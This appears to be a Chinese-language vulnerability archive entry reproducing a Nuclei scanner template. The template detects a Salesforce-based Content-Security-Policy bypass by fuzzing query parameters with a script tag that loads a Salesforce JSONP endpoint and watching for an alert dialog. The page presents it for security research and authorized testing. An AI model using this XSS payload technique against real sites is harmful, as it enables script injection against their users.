---
title: 'salesforce-csp-bypass: Content-Security-Policy Bypass - salesforce'
cve: ''
severity: 中危
type: ''
vendor: ''
product: salesforce
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/salesforce-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/IZ4CcSccWvHgjlbUxjGzsKW4u_Flij02DQ8CCU2NpZU8TEtpCCmznTm0TR8f7VtGF5d-7uCJfW42qlkNRezNoCOOBbSzUCptAhNBhQ7etFs
references:
- https://s4e.io/tools/salesforce-content-security-policy-bypass-scanner
- https://salesforce.stackexchange.com/questions/257887/way-to-bypass-csp-limitations
- https://help.salesforce.com/s/articleView?id=xcloud.shr_content_security_policy_protection.htm&language=en_US&type=5
- https://developer.salesforce.com/docs/platform/lightning-components-security/guide/content-security-policy-intro.html
- https://encryptcentral.com/forcedleak-salesforce-agentforce-vulnerability/
- https://cve.imfht.com/poc_detail/8aac377825ea35a4502a76c7f99fdaad32126d78
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
---

# salesforce-csp-bypass: Content-Security-Policy Bypass - salesforce

> 数据来源：[BiuPoC](https://poc.biu.life/ti/IZ4CcSccWvHgjlbUxjGzsKW4u_Flij02DQ8CCU2NpZU8TEtpCCmznTm0TR8f7VtGF5d-7uCJfW42qlkNRezNoCOOBbSzUCptAhNBhQ7etFs) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：salesforce
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: salesforce-csp-bypass

info:
  name: Content-Security-Policy Bypass - salesforce
  author: Jaenact
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,salesforce-api,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "salesforce.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: salesforce_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://omtr2.partners.salesforce.com/id?callback=alert"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "salesforce_csp_xss == true"
# digest: 490a004630440220078236d8298d593d3c7e72c8440b3057720cdba3ff6c7f8a3d6985a2c26145490220321d8259f8cd2437b29625788b25d6a69e1487c53594830ff39b1cff8af4f54c:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_salesforce-csp-bypass-content-security-policy-bypass-salesforce.yaml`](../../pocs/2025/2025_salesforce-csp-bypass-content-security-policy-bypass-salesforce.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/salesforce-csp-bypass.yaml
- https://s4e.io/tools/salesforce-content-security-policy-bypass-scanner
- https://salesforce.stackexchange.com/questions/257887/way-to-bypass-csp-limitations
- https://help.salesforce.com/s/articleView?id=xcloud.shr_content_security_policy_protection.htm&language=en_US&type=5
- https://developer.salesforce.com/docs/platform/lightning-components-security/guide/content-security-policy-intro.html
- https://encryptcentral.com/forcedleak-salesforce-agentforce-vulnerability/
- https://cve.imfht.com/poc_detail/8aac377825ea35a4502a76c7f99fdaad32126d78
- https://hacktricks.wiki/en/pentesting-web/content-security-policy-csp-bypass/index.html
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
